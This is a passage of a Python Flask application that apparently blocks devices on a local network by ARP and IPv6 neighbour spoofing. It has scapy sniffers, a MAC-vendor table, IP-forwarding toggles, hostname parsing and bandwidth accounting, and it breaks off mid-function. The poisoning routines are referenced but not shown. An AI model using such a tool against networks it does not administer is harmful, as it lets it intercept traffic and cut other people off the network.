import os
import re
import sys
import time
import random
import atexit
import struct
import signal
import ipaddress
import threading
import subprocess
import json
import socket
import http.client
import xml.etree.ElementTree as ET
from urllib.parse import urlsplit
from concurrent.futures import ThreadPoolExecutor, wait
from collections import deque
from flask import (
    Flask, render_template, jsonify, request, session, redirect, url_for, abort,
)
from scapy.all import (
    ARP, Ether, srp, sendp, send, conf, IP, UDP, TCP, ICMP, Raw, sr1, sniff,
    AsyncSniffer, IPv6, ICMPv6ND_NA, ICMPv6ND_RA, ICMPv6ND_NS,
    ICMPv6NDOptDstLLAddr, ICMPv6NDOptSrcLLAddr, ICMPv6DestUnreach, DNS, DNSQR,
    DNSRR, BOOTP, DHCP, get_if_hwaddr,
)
from scapy.layers.netbios import (
    NBNSHeader, NBNSNodeStatusRequest, NBNSQueryRequest,
    NBNSNodeStatusResponse, NBNSNodeStatusResponseService, NBNSQueryResponse,
)
from scapy.layers.dhcp import *
from auth import AuthManager, csrf_token, csrf_ok, audit
from firewall import FirewallManager, PROFILES, valid_mac, valid_ports, valid_nets

app = Flask(__name__)

# --- Configuration & Storage ---
DB_FILE = "devices.json"
BLOCKLIST_FILE = "blocklist.json"

def load_db():
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, 'r') as f:
                return json.load(f)
        except: pass
    return {"devices": {}}

def save_db(db):
    try:
        with open(DB_FILE, 'w') as f:
            json.dump(db, f, indent=4)
    except: pass

def load_blocklist():
    if os.path.exists(BLOCKLIST_FILE):
        try:
            with open(BLOCKLIST_FILE, 'r') as f:
                data = json.load(f)
            if isinstance(data, list):
                return {str(m).lower() for m in data if valid_mac(m)}
        except Exception:
            pass
    return set()

def save_blocklist(macs):
    try:
        with open(BLOCKLIST_FILE, 'w') as f:
            json.dump(sorted(macs), f, indent=2)
    except Exception:
        pass

# --- Network Configuration Utilities ---

# Expanded OUI to Vendor mapping for brands popular in Pakistan & Global
VENDORS = {
    # Apple
    "00:03:93": "Apple", "00:05:02": "Apple", "00:0A:27": "Apple", "00:0A:95": "Apple",
    "00:11:24": "Apple", "00:14:51": "Apple", "00:16:CB": "Apple", "00:17:F2": "Apple",
    "00:19:E3": "Apple", "B0:D0:63": "Apple", "C0:E1:AC": "Apple", "D0:B3:3F": "Apple",
    # Samsung
    "00:00:F0": "Samsung", "00:07:AB": "Samsung", "00:0D:E5": "Samsung", "00:12:47": "Samsung",
    "00:15:99": "Samsung", "00:16:32": "Samsung", "00:16:DB": "Samsung", "00:17:B9": "Samsung",
    "00:17:C9": "Samsung", "00:18:AF": "Samsung", "00:1B:98": "Samsung", "F4:D4:88": "Samsung",
    # Xiaomi / Redmi
    "00:9E:C1": "Xiaomi", "00:EC:0A": "Xiaomi", "14:F6:5A": "Xiaomi", "18:59:36": "Xiaomi",
    "28:6C:07": "Xiaomi", "34:80:B3": "Xiaomi", "50:64:2B": "Xiaomi", "58:44:98": "Xiaomi",
    "64:09:80": "Xiaomi", "74:51:BA": "Xiaomi", "8C:BE:BE": "Xiaomi", "98:22:EF": "Xiaomi",
    "9C:99:A0": "Xiaomi", "A4:50:46": "Xiaomi", "AC:F7:F3": "Xiaomi", "C4:36:6C": "Xiaomi",
    # Vivo / iQOO
    "00:E5:EE": "Vivo", "04:D1:6E": "Vivo", "0C:71:0D": "Vivo", "28:5D:8E": "Vivo",
    "40:41:A5": "Vivo", "44:F4:59": "Vivo", "4C:F4:5B": "Vivo", "50:5F:F5": "Vivo",
    "5C:62:8B": "Vivo", "6C:F5:C6": "Vivo", "74:05:A5": "Vivo", "84:7B:57": "Vivo",
    "A8:BA:F3": "Vivo", "B0:73:45": "Vivo", "D0:22:BE": "Vivo", "F4:02:28": "Vivo",
    # Oppo / Realme / OnePlus
    "04:CB:88": "Oppo", "10:A8:29": "Oppo", "10:C6:1F": "Oppo", "14:3E:60": "Oppo",
    "1C:53:79": "Oppo", "24:CF:21": "Oppo", "34:E0:CF": "Oppo", "38:97:D1": "Oppo",
    "40:9C:28": "Oppo", "4C:D1:46": "Oppo", "50:8A:06": "Oppo", "58:85:E9": "Oppo",
    "60:21:C0": "Oppo", "64:2F:A0": "Oppo", "70:09:BE": "Oppo", "78:F7:BE": "Oppo",
    "80:EA:CA": "Oppo", "84:53:0C": "Oppo", "8C:E0:41": "Oppo", "94:65:2D": "Oppo",
    "98:02:8B": "Oppo", "A0:91:C8": "Oppo", "A4:D1:8C": "Oppo", "B0:D5:9D": "Oppo",
    "BC:D1:1F": "Oppo", "C0:38:96": "Oppo", "CC:63:F5": "Oppo", "E0:C3:D9": "Oppo",
    "F4:4E:FD": "Oppo", "F8:8C:21": "Oppo", "FC:58:FA": "Oppo",
    # Infinix / Tecno / Itel (Transsion)
    "00:08:22": "Infinix/Transsion", "00:18:AE": "Infinix/Transsion", "00:27:07": "Infinix/Transsion",
    "04:92:26": "Infinix/Transsion", "08:F0:4B": "Infinix/Transsion", "14:2D:21": "Infinix/Transsion",
    "1C:7B:21": "Infinix/Transsion", "24:C6:96": "Infinix/Transsion", "2C:F0:EE": "Infinix/Transsion",
    "30:CF:F0": "Infinix/Transsion", "48:57:02": "Infinix/Transsion", "50:C1:2B": "Infinix/Transsion",
    "68:D2:C2": "Infinix/Transsion", "74:96:B3": "Infinix/Transsion", "84:F0:46": "Infinix/Transsion",
    "9C:13:21": "Infinix/Transsion", "B4:62:93": "Infinix/Transsion", "C4:AB:12": "Infinix/Transsion",
    "D8:CB:8A": "Infinix/Transsion", "E4:8D:12": "Infinix/Transsion", "F0:65:DD": "Infinix/Transsion",
    # Huawei
    "00:18:82": "Huawei", "00:25:9E": "Huawei", "00:E0:FC": "Huawei", "04:F9:38": "Huawei",
    "08:19:A6": "Huawei", "0C:37:DC": "Huawei", "10:1B:54": "Huawei", "10:47:80": "Huawei",
    "10:C6:1F": "Huawei", "14:5B:D1": "Huawei", "18:DE:D7": "Huawei", "1C:1D:67": "Huawei",
    "20:08:ED": "Huawei", "20:2B:C1": "Huawei", "24:09:75": "Huawei", "24:1F:A0": "Huawei",
    # HP (Hewlett-Packard)
    "00:01:E6": "HP", "00:08:02": "HP", "00:0B:CD": "HP", "00:0E:7F": "HP",
    "00:11:0A": "HP", "00:13:21": "HP", "00:16:35": "HP", "00:17:08": "HP",
    "00:18:FE": "HP", "00:19:BB": "HP", "00:1A:4B": "HP", "00:1B:78": "HP",
    "00:1C:C4": "HP", "00:1E:0B": "HP", "00:1F:29": "HP", "00:21:5A": "HP",
    "00:22:64": "HP", "00:23:47": "HP", "00:24:81": "HP", "00:25:B3": "HP",
    "00:26:55": "HP", "04:09:73": "HP", "08:2E:5F": "HP", "0C:C4:7A": "HP",
    # Dell
    "00:06:5B": "Dell", "00:08:74": "Dell", "00:0B:DB": "Dell", "00:0D:56": "Dell",
    "00:0F:1F": "Dell", "00:11:43": "Dell", "00:12:3F": "Dell", "00:13:72": "Dell",
    "00:14:22": "Dell", "00:15:C5": "Dell", "00:16:76": "Dell", "00:18:8B": "Dell",
    "00:19:B9": "Dell", "00:1A:A0": "Dell", "00:1B:21": "Dell", "00:1C:23": "Dell",
    "00:1D:09": "Dell", "00:1E:4F": "Dell", "00:1F:29": "Dell", "00:21:70": "Dell",
    "00:22:19": "Dell", "00:23:AE": "Dell", "00:24:E8": "Dell", "00:25:64": "Dell",
    "00:26:B9": "Dell", "04:7D:7B": "Dell", "0C:D1:08": "Dell", "14:FE:B5": "Dell",
    # Lenovo
    "00:11:FD": "Lenovo", "00:12:FE": "Lenovo", "00:14:DF": "Lenovo", "00:15:58": "Lenovo",
    "00:19:40": "Lenovo", "00:1A:99": "Lenovo", "00:21:CC": "Lenovo", "04:7B:CB": "Lenovo",
    "08:3E:8E": "Lenovo", "0C:54:15": "Lenovo", "10:62:E5": "Lenovo", "20:76:8F": "Lenovo",
    # ASUS
    "00:0C:6E": "ASUSTek", "00:0E:A6": "ASUSTek", "00:11:2F": "ASUSTek", "00:13:D3": "ASUSTek",
    "00:15:F2": "ASUSTek", "00:17:31": "ASUSTek", "00:18:F3": "ASUSTek", "00:1A:92": "ASUSTek",
    "00:1B:FC": "ASUSTek", "00:1D:60": "ASUSTek", "00:1E:8C": "ASUSTek", "00:1F:C6": "ASUSTek",
    "00:22:15": "ASUSTek", "00:23:54": "ASUSTek", "00:24:8C": "ASUSTek", "00:26:18": "ASUSTek",
    "04:92:26": "ASUSTek", "08:60:6E": "ASUSTek", "0C:9D:92": "ASUSTek", "10:7B:44": "ASUSTek",
    # Acer
    "00:01:2E": "Acer", "00:04:20": "Acer", "00:0B:4D": "Acer", "00:1E:33": "Acer",
    "00:1F:16": "Acer", "00:23:7D": "Acer", "00:26:2D": "Acer", "10:14:4F": "Acer",
    # TP-Link
    "00:1D:0F": "TP-Link", "00:21:29": "TP-Link", "00:23:CD": "TP-Link", "00:25:86": "TP-Link",
    "00:27:19": "TP-Link", "14:CC:20": "TP-Link", "18:A6:F7": "TP-Link", "18:D6:C7": "TP-Link",
    "30:B5:C2": "TP-Link", "3C:46:D8": "TP-Link", "40:11:BF": "TP-Link", "40:11:BF": "TP-Link",
    # D-Link
    "00:05:5D": "D-Link", "00:0D:88": "D-Link", "00:0E:A6": "D-Link", "00:0F:3D": "D-Link",
    "00:11:95": "D-Link", "00:30:BD": "D-Link", "04:A1:51": "D-Link", "0C:5D:10": "D-Link",
    # Tenda
    "00:B0:0C": "Tenda", "04:95:E6": "Tenda", "08:40:F3": "Tenda", "50:2B:73": "Tenda",
    "C8:3A:35": "Tenda", "D4:6E:0E": "Tenda", "E8:65:D4": "Tenda", "F4:C3:52": "Tenda",
    # Mercusys
    "50:91:E3": "Mercusys", "60:99:A1": "Mercusys", "A0:8E:15": "Mercusys", "BC:3F:8F": "Mercusys",
    "D4:6E:5E": "Mercusys", "F4:5C:89": "Mercusys",
    # Specifics from user scan
    "EC:75:0C": "Tenda", "F4:6D:3F": "TP-Link", "90:78:B2": "Xiaomi", "60:FF:9E": "TP-Link",
}

class ArpManager:
    def __init__(self):
        self.interface = conf.iface
        self.lock = threading.RLock()
        self.local_ip = self._detect_local_ip()
        self.real_mac = self._get_interface_mac()
        self.gateway_ip = self._detect_gateway()
        self.gateway_mac = self._get_mac(self.gateway_ip) if self.gateway_ip else None
        self._detect_subnet()
        self.gateway_ipv6 = self._detect_gateway_ipv6()
        self.local_ipv6_ll = self._get_local_ipv6_ll()
        self.local_nets4, self.local_nets6 = self._detect_local_nets()
        self.active_targets = {}
        self.known_macs = {}
        self.ipv6_by_mac = {}
        self.hostname_by_mac = {}
        self.hostname_by_ip = {}
        self._name_priority_ip = {}
        self._name_priority_mac = {}
        self._name_ip_mac = {}
        self._mdns_last_query = 0
        self._nbns_last_broadcast = 0
        self._ssdp_last_query = 0
        self._ssdp_cache = {}
        self.bandwidth_stats = {}
        self.is_running = True
        self.global_state = False
        self.block_mode = "both"
        self.block_profile = "all"
        self.block_ports = []
        self.block_allow_ports = []
        self.block_allow_ips = []
        self.bw_lock = threading.Lock()
        self._reset_times = {}
        self._poison_cache = {}
        self._last_repoison = {}
        self._seen_snapshot = {}
        self.events = deque(maxlen=100)
        self._event_seq = 0
        self.periodic_interval = None
        self.periodic_thread = None
        self.pulse_duration = None
        self.pulse_timer = None
        self._pulse_token = 0
        self._orig_forwarding = self._read_forwarding()
        self.blocklist = load_blocklist()
        self.firewall = FirewallManager(
            gateway_ip=self.gateway_ip,
            gateway_ipv6=self.gateway_ipv6,
            local_nets4=self.local_nets4,
            local_nets6=self.local_nets6,
            logger=lambda msg: print(f"[firewall] {msg}"),
        )
        self.sniffer = None
        self.sniff_thread = None
        self._init_system()

    def _init_system(self):
        self._start_sniffers()

    def _start_sniffers(self):
        try:
            self.sniffer = AsyncSniffer(
                iface=self.interface, filter="arp or ip or ip6",
                prn=self._dispatch_packet, store=False,
            )
            self.sniffer.start()
        except Exception as exc:
            print(f"[!] AsyncSniffer start failed: {exc}")
            try:
                self.sniffer = AsyncSniffer(
                    iface=self.interface, prn=self._dispatch_packet, store=False,
                )
                self.sniffer.start()
            except Exception as exc2:
                print(f"[!] AsyncSniffer unavailable: {exc2}")
                self.sniff_thread = threading.Thread(
                    target=self._sniff_fallback, daemon=True
                )
                self.sniff_thread.start()

    def _sniff_fallback(self):
        try:
            sniff(
                iface=self.interface, filter="arp or ip or ip6",
                prn=self._dispatch_packet, store=0,
            )
        except Exception:
            try:
                sniff(iface=self.interface, prn=self._dispatch_packet, store=0)
            except Exception:
                pass

    def _dispatch_packet(self, pkt):
        for handler in (
            self._handle_bandwidth,
            self._handle_dns,
            self._handle_dhcp,
            self._handle_arp_ndp,
            self._handle_reset4,
            self._handle_reset6,
            self._handle_discovery,
            self._handle_repoison,
        ):
            try:
                handler(pkt)
            except Exception:
                pass

    def _detect_local_nets(self):
        nets4, nets6 = [], []
        for family, bucket in (("-4", nets4), ("-6", nets6)):
            try:
                out = subprocess.run(
                    ["ip", family, "addr", "show", "dev", str(self.interface)],
                    capture_output=True, text=True, timeout=3,
                ).stdout
            except Exception:
                out = ""
            for addr, prefix in re.findall(r"inet6?\s+([0-9a-fA-F:.]+)/(\d+)", out):
                try:
                    net = ipaddress.ip_network(f"{addr}/{prefix}", strict=False)
                except ValueError:
                    continue
                if net.version == 4 and net.is_loopback:
                    continue
                if net.version == 6 and net.is_loopback:
                    continue
                text = str(net)
                if text not in bucket:
                    bucket.append(text)
        if not nets4:
            try:
                nets4 = [str(ipaddress.ip_network(self._subnet_str, strict=False))]
            except Exception:
                nets4 = []
        if not nets6:
            nets6 = ["fe80::/10"]
        return nets4, nets6

    def _read_forwarding(self):
        values = {}
        paths = {
            "ipv4": "/proc/sys/net/ipv4/ip_forward",
            "ipv6_all": "/proc/sys/net/ipv6/conf/all/forwarding",
            "ipv6_if": f"/proc/sys/net/ipv6/conf/{self.interface}/forwarding",
        }
        for key, path in paths.items():
            try:
                with open(path) as fh:
                    values[key] = fh.read().strip()
            except OSError:
                pass
        return values

    def _restore_forwarding(self):
        paths = {
            "ipv4": "/proc/sys/net/ipv4/ip_forward",
            "ipv6_all": "/proc/sys/net/ipv6/conf/all/forwarding",
            "ipv6_if": f"/proc/sys/net/ipv6/conf/{self.interface}/forwarding",
        }
        for key, path in paths.items():
            value = self._orig_forwarding.get(key)
            if value is None:
                continue
            try:
                with open(path, "w") as fh:
                    fh.write(value)
            except OSError:
                pass

    def _detect_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(('10.255.255.255', 1))
            return s.getsockname()[0]
        except Exception:
            return '127.0.0.1'
        finally:
            s.close()

    def _get_interface_mac(self):
        try:
            mac = get_if_hwaddr(self.interface)
            if mac and mac != "00:00:00:00:00:00":
                return mac
        except Exception:
            pass
        try:
            with open(f"/sys/class/net/{self.interface}/address") as f:
                return f.read().strip()
        except Exception:
            return "00:11:22:33:44:55"

    def _detect_gateway(self):
        try: return conf.route.route("0.0.0.0")[2]
        except Exception: return None

    @staticmethod
    def _ip_to_int(ip):
        return struct.unpack("!I", socket.inet_aton(ip))[0]

    def _detect_subnet(self):
        self.network_int = None
        self.netmask_int = None
        self.prefix = 24
        self._subnet_str = None

        try:
            with open("/proc/net/route") as f:
                for line in f.readlines()[1:]:
                    parts = line.split()
                    if len(parts) < 8 or parts[0] != self.interface:
                        continue
                    try:
                        dest = struct.pack("<I", int(parts[1], 16))
                        mask = struct.pack("<I", int(parts[7], 16))
                        dest_ip = socket.inet_ntoa(dest)
                        mask_ip = socket.inet_ntoa(mask)
                        mask = self._ip_to_int(mask_ip)
                    except Exception:
                        continue
                    if mask == 0:
                        continue
                    if (self._ip_to_int(self.local_ip) & self._ip_to_int(mask_ip)) != (self._ip_to_int(dest_ip) & self._ip_to_int(mask_ip)):
                        continue
                    prefix = sum(bin(int(x)).count("1") for x in mask_ip.split("."))
                    if prefix < 20:
                        continue
                    self.network_int = self._ip_to_int(dest_ip) & self._ip_to_int(mask_ip)
                    self.netmask_int = self._ip_to_int(mask_ip)
                    self.prefix = prefix
                    self._subnet_str = f"{socket.inet_ntoa(struct.pack('!I', self.network_int))}/{prefix}"
                    return
        except Exception:
            pass

        anchor = self.gateway_ip or self.local_ip
        if anchor and "." in anchor:
            base = ".".join(anchor.split(".")[:-1]) + ".0"
            self.network_int = self._ip_to_int(base)
            self.netmask_int = 0xFFFFFF00
            self.prefix = 24
            self._subnet_str = f"{base}/24"

    def _is_local_ip(self, ip):
        if not ip or self.network_int is None:
            return False
        try:
            val = self._ip_to_int(ip)
        except Exception:
            return False
        return (val & self.netmask_int) == (self.network_int & self.netmask_int)

    @staticmethod
    def _mode_allows(mode, family):
        return mode == "both" or mode == family

    def set_block_mode(self, mode):
        if mode not in ("ipv4", "ipv6", "both"):
            return False, "Invalid mode. Use ipv4, ipv6, or both."
        with self.lock:
            self.block_mode = mode
            targets = [
                (ip, info.get("mac"), info.get("profile", "all"),
                 info.get("ports"), info.get("allow_ports"), info.get("allow_ips"))
                for ip, info in self.active_targets.items()
            ]
        for ip, mac, profile, ports, allow_ports, allow_ips in targets:
            if mac:
                self._ensure_attack(ip, mac, mode, profile, ports, allow_ports, allow_ips)
        return True, f"Blocking mode set to {mode}"

    def set_block_profile(self, profile, ports=None, allow_ports=None,
                          allow_ips=None):
        if profile not in PROFILES:
            return False, f"Invalid profile. Use one of: {', '.join(PROFILES)}."
        if profile == "ports" and not valid_ports(ports):
            return False, "Ports profile requires at least one valid port."
        with self.lock:
            self.block_profile = profile
            new_ports = valid_ports(ports) if ports is not None else list(self.block_ports)
            new_allow_ports = (valid_ports(allow_ports) if allow_ports is not None
                               else list(self.block_allow_ports))
            new_allow_ips = (valid_nets(allow_ips) if allow_ips is not None
                             else list(self.block_allow_ips))
            self.block_ports = new_ports
            self.block_allow_ports = new_allow_ports
            self.block_allow_ips = new_allow_ips
            targets = [
                (ip, info.get("mac"), info.get("mode", self.block_mode))
                for ip, info in self.active_targets.items()
            ]
        for ip, mac, mode in targets:
            if mac:
                self._ensure_attack(
                    ip, mac, mode, profile, new_ports, new_allow_ports, new_allow_ips
                )
        return True, f"Blocking profile set to {profile}"

    def _target_mode(self, ip=None, mac=None):
        with self.lock:
            if ip:
                info = self.active_targets.get(ip)
                if info and info.get("running"):
                    return info.get("mode", self.block_mode)
            if mac:
                mac = mac.lower()
                for info in self.active_targets.values():
                    if info.get("running") and str(info.get("mac", "")).lower() == mac:
                        return info.get("mode", self.block_mode)
            if self.global_state:
                return self.block_mode
        return self.block_mode

    def _is_blocked_ip(self, ip, family="ipv4"):
        if not ip or ip in (self.gateway_ip, self.local_ip):
            return False
        if not self._is_local_ip(ip):
            return False
        with self.lock:
            if self.global_state:
                mode = self.block_mode
                blocked = True
            else:
                info = self.active_targets.get(ip)
                blocked = bool(info and info.get("running"))
                mode = info.get("mode", self.block_mode) if info else self.block_mode
        return blocked and self._mode_allows(mode, family)

    def _is_attacking_device(self, ip):
        if not ip or ip in (self.gateway_ip, self.local_ip):
            return False
        with self.lock:
            if self.global_state:
                return True
            info = self.active_targets.get(ip)
            return bool(info and info.get("running"))

    def _mac_is_tracked(self, mac):
        mac = (mac or "").lower()
        with self.lock:
            return any(
                str(info.get("mac", "")).lower() == mac and info.get("running")
                for info in self.active_targets.values()
            )

    def _is_blocked_mac(self, mac, family="ipv4"):
        if not mac:
            return False
        mac = mac.lower()
        if mac.startswith(("33:33", "ff:ff", "01:00:5e")):
            return False
        if mac in (self.real_mac.lower(), (self.gateway_mac or "").lower()):
            return False
        with self.lock:
            if self.global_state:
                mode = self.block_mode
                blocked = True
            else:
                matched = None
                for info in self.active_targets.values():
                    if info.get("running") and str(info.get("mac", "")).lower() == mac:
                        matched = info
                        break
                blocked = matched is not None or mac in self.blocklist
                mode = matched.get("mode", self.block_mode) if matched else self.block_mode
        return blocked and self._mode_allows(mode, family)

    def _get_target_mac(self, ip):
        with self.lock:
            info = self.active_targets.get(ip)
            if info and info.get("mac"):
                return info["mac"]
            return self.known_macs.get(ip)

    def _detect_gateway_ipv6(self):
        try:
            out = subprocess.run(
                ["ip", "-6", "route", "show", "default"],
                capture_output=True, text=True, timeout=2
            ).stdout
            for line in out.splitlines():
                m = re.search(r"via\s+(fe80::[0-9a-fA-F:]+)", line)
                if m:
                    return m.group(1)
        except Exception:
            pass
        try:
            out = subprocess.run(
                ["ip", "-6", "neigh", "show", "dev", str(self.interface)],
                capture_output=True, text=True, timeout=2
            ).stdout
            for line in out.splitlines():
                if "fe80::" not in line:
                    continue
                ll = line.split()[0]
                if (self.gateway_mac and self.gateway_mac.lower() in line.lower()) or "router" in line.lower():
                    return ll
        except Exception:
            pass
        try:
            if self.gateway_mac:
                b = [int(x, 16) for x in self.gateway_mac.split(":")]
                b[0] ^= 0x02
                return "fe80::%02x%02x:%02xff:fe%02x:%02x%02x" % (
                    b[0], b[1], b[2], b[3], b[4], b[5]
                )
        except Exception:
            pass
        return None

    def _get_local_ipv6_ll(self):
        try:
            out = subprocess.run(
                ["ip", "-6", "addr", "show", "dev", str(self.interface), "scope", "link"],
                capture_output=True, text=True, timeout=2
            ).stdout
            m = re.search(r"inet6\s+(fe80::[0-9a-fA-F:]+)/", out)
            if m:
                return m.group(1)
        except Exception:
            pass
        try:
            b = [int(x, 16) for x in self.real_mac.split(":")]
            b[0] ^= 0x02
            return "fe80::%02x%02x:%02xff:fe%02x:%02x%02x" % (
                b[0], b[1], b[2], b[3], b[4], b[5]
            )
        except Exception:
            return None

    def _toggle_ip_forwarding(self, enable=False):
        val = "1" if enable else "0"
        paths = [
            "/proc/sys/net/ipv4/ip_forward",
            "/proc/sys/net/ipv6/conf/all/forwarding",
            f"/proc/sys/net/ipv6/conf/{self.interface}/forwarding",
        ]
        for path in paths:
            try:
                with open(path, "w") as f:
                    f.write(val)
            except Exception:
                pass

    def _get_mac(self, ip):
        if not ip:
            return None
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
            if ans:
                return ans[0][1].hwsrc
        except Exception:
            pass
        return None

    def _handle_bandwidth(self, pkt):
        """Per-IP bandwidth accounting."""
        try:
            if not pkt.haslayer(IP):
                return
            src = pkt[IP].src
            dst = pkt[IP].dst
            if not (self._is_local_ip(src) or self._is_local_ip(dst)):
                return
            size = len(pkt)
            now = time.time()
            with self.bw_lock:
                for ip in (src, dst):
                    entry = self.bandwidth_stats.get(ip)
                    if entry is None:
                        entry = {"bytes": 0, "last_kbps": 0, "last_time": now}
                        self.bandwidth_stats[ip] = entry
                    entry["bytes"] += size
        except Exception:
            pass

    def get_bandwidth(self, ip):
        now = time.time()
        with self.bw_lock:
            stats = self.bandwidth_stats.get(ip)
            if not stats:
                return 0
            elapsed = now - stats["last_time"]
            if elapsed >= 1.0:
                kbps = (stats["bytes"] * 8) / (elapsed * 1024)
                stats["last_kbps"] = round(kbps, 2)
                stats["bytes"] = 0
                stats["last_time"] = now
            return stats["last_kbps"]

    def _detect_icon(self, vendor, name):
        name = name.lower()
        vendor = vendor.lower()
        if "apple" in vendor or "iphone" in name or "ipad" in name: return "mobile-alt"
        if "samsung" in vendor or "vivo" in vendor or "oppo" in vendor or "xiaomi" in vendor or "infinix" in vendor: return "mobile-alt"
        if "tv" in name or "smart" in name or "bravia" in name: return "tv"
        if "playstation" in name or "xbox" in name or "nintendo" in name: return "gamepad"
        if "desktop" in name or "pc" in name: return "desktop"
        if "laptop" in name or "hp" in vendor or "dell" in vendor or "lenovo" in vendor: return "laptop"
        return "laptop"

    @staticmethod
    def _decode_text(value):
        if isinstance(value, bytes):
            try:
                return value.decode("utf-8", errors="ignore")
            except Exception:
                return ""
        if isinstance(value, str):
            return value
        if isinstance(value, (tuple, list)):
            for item in value:
                text = ArpManager._decode_text(item)
                if text:
                    return text
        return ""

    def _clean_hostname(self, value):
        raw = self._decode_text(value).replace("\x00", "").strip().strip(".")
        if not raw:
            return None
        lower = raw.lower()
        if lower in (
            "localhost", "unknown", "unknown device", "*", "-", "none",
            "isatap", "wpad", "local", "_services",
        ):
            return None
        if lower.endswith((".in-addr.arpa", ".ip6.arpa", ".arpa")):
            return None
        if lower.startswith(("_", "isatap.", "wpad.")):
            return None
        for suffix in (
            ".localdomain", ".local", ".lan", ".home.arpa", ".home", ".internal",
        ):
            if lower.endswith(suffix):
                raw = raw[:-len(suffix)]
                lower = lower[:-len(suffix)]
                break
        if not raw:
            return None
        if "." in raw:
            raw = raw.split(".")[0]
        raw = re.sub(r"\s+", " ", raw).strip(" .-_")
        if not raw or len(raw) > 80:
            return None
        if any(ord(c) < 32 or ord(c) == 127 for c in raw):
            return None
        if not re.search(r"[A-Za-z0-9]", raw):
            return None
        if raw.lower() in ("localhost", "unknown", "unknown-device", "unknown_device"):
            return None
        return raw

    def _remember_name(self, value, ip=None, mac=None, priority=1):
        name = self._clean_hostname(value)
        if not name:
            return None
        with self.lock:
            mac_l = str(mac).lower() if mac else None
            if ip and mac_l:
                key = str(ip)
                bound = self._name_ip_mac.get(key)
                if bound and bound != mac_l:
                    self.hostname_by_ip.pop(key, None)
                    self._name_priority_ip.pop(key, None)
                    self._name_ip_mac.pop(key, None)
            if mac_l:
                old = self.hostname_by_mac.get(mac_l)
                old_pri = self._name_priority_mac.get(mac_l, 0)
                if old is None or priority > old_pri or (priority == old_pri and old != name):
                    self.hostname_by_mac[mac_l] = name
                    self._name_priority_mac[mac_l] = priority
            if ip:
                key = str(ip)
                old = self.hostname_by_ip.get(key)
                old_pri = self._name_priority_ip.get(key, 0)
                if old is None or priority > old_pri or (priority == old_pri and old != name):
                    self.hostname_by_ip[key] = name
                    self._name_priority_ip[key] = priority
                    if mac_l:
                        self._name_ip_mac[key] = mac_l
        return name

    def _lookup_cached_name(self, ip=None, mac=None):
        best = None
        with self.lock:
            if ip:
                name = self.hostname_by_ip.get(str(ip))
                if name:
                    best = (name, self._name_priority_ip.get(str(ip), 0))
            if mac:
                mac_l = str(mac).lower()
                name = self.hostname_by_mac.get(mac_l)
                if name:
                    pri = self._name_priority_mac.get(mac_l, 0)
                    if best is None or pri > best[1]:
                        best = (name, pri)
        return best[0] if best else None

    def _link_cached_name(self, ip, mac):
        if not ip or not mac:
            return
        mac_l = str(mac).lower()
        with self.lock:
            key = str(ip)
            bound = self._name_ip_mac.get(key)
            if bound and bound != mac_l:
                self.hostname_by_ip.pop(key, None)
                self._name_priority_ip.pop(key, None)
                self._name_ip_mac.pop(key, None)
            ip_name = self.hostname_by_ip.get(key)
            ip_pri = self._name_priority_ip.get(key, 0)
            mac_name = self.hostname_by_mac.get(mac_l)
            mac_pri = self._name_priority_mac.get(mac_l, 0)
        if ip_name and ip_pri >= mac_pri:
            self._remember_name(ip_name, ip=ip, mac=mac_l, priority=ip_pri or 1)
        elif mac_name:
            self._remember_name(mac_name, ip=ip, mac=mac_l, priority=mac_pri or 1)

    @staticmethod
    def _dns_records_from_field(field):
        out = []
        seen = set()
        if field is None:
            return out
        items = field if isinstance(field, (list, tuple)) else [field]
        for item in items:
            cur = item
            for _ in range(64):
                if cur is None:
                    break
                if cur.haslayer(DNSRR):
                    rr = cur.getlayer(DNSRR)
                    marker = id(rr)
                    if marker not in seen:
                        seen.add(marker)
                        out.append(rr)
                nxt = getattr(cur, "payload", None)
                if nxt is None or not nxt.haslayer(DNSRR):
                    break
                cur = nxt
        return out

    @staticmethod
    def _dns_answer_records(pkt):
        try:
            if not pkt.haslayer(DNS):
                return []
            dns = pkt[DNS]
            out = []
            seen = set()
            for field in (dns.an, dns.ns, dns.ar):
                for rr in ArpManager._dns_records_from_field(field):
                    marker = id(rr)
                    if marker not in seen:
                        seen.add(marker)
                        out.append(rr)
            return out
        except Exception:
            return []

    @staticmethod
    def _text_values(value):
        if value is None:
            return []
        if isinstance(value, str):
            return [value]
        if isinstance(value, bytes):
            return [value.decode("utf-8", errors="ignore")]
        if isinstance(value, (list, tuple)):
            out = []
            for item in value:
                out.extend(ArpManager._text_values(item))
            return out
        target = getattr(value, "target", None)
        if target is not None:
            return ArpManager._text_values(target)
        return []

    def _dns_ip_address(self, rdata):
        if isinstance(rdata, bytes) and len(rdata) in (4, 16):
            family = socket.AF_INET if len(rdata) == 4 else socket.AF_INET6
            try:
                return socket.inet_ntop(family, rdata)
            except OSError:
                pass
        for text in self._text_values(rdata):
            candidate = text.strip()
            try:
                return str(ipaddress.ip_address(candidate))
            except ValueError:
                continue
        return None

    def _dns_txt_values(self, rdata):
        out = []
        for text in self._text_values(rdata):
            for part in re.split(r"[\x00\r\n]+", text):
                part = part.strip()
                if not part:
                    continue
                if "=" in part:
                    key, value = part.split("=", 1)
                    out.append((key.strip().lower(), value.strip()))
                else:
                    out.append(("", part))
        return out

    def _nbns_node_name(self, resp):
        try:
            node_names = resp.NODE_NAME or []
            if not isinstance(node_names, (list, tuple)):
                node_names = [node_names]
            fallback = None
            for svc in node_names:
                suffix = getattr(svc, "SUFFIX", None)
                if suffix not in (None, 0, 0x20, 0x03):
                    continue
                name = self._clean_hostname(getattr(svc, "NETBIOS_NAME", None))
                if not name:
                    continue
                if suffix == 0:
                    return name
                if fallback is None:
                    fallback = name
            if fallback:
                return fallback
        except Exception:
            pass
        return self._clean_hostname(getattr(resp, "RR_NAME", None))

    def _handle_dns_names(self, pkt, src_ip, src_mac=None):
        try:
            if not pkt.haslayer(DNS) or not pkt.haslayer(UDP):
                return
            ports = {int(pkt[UDP].sport), int(pkt[UDP].dport)}
            if not ports.intersection({5353, 5355}):
                return
            dns = pkt[DNS]
            if dns.qr == 0:
                return
            for rr in self._dns_answer_records(pkt):
                rrname = self._decode_text(rr.rrname)
                rtype = int(rr.type) if rr.type is not None else 0
                rdata = rr.rdata
                name_from_rr = self._clean_hostname(rrname)
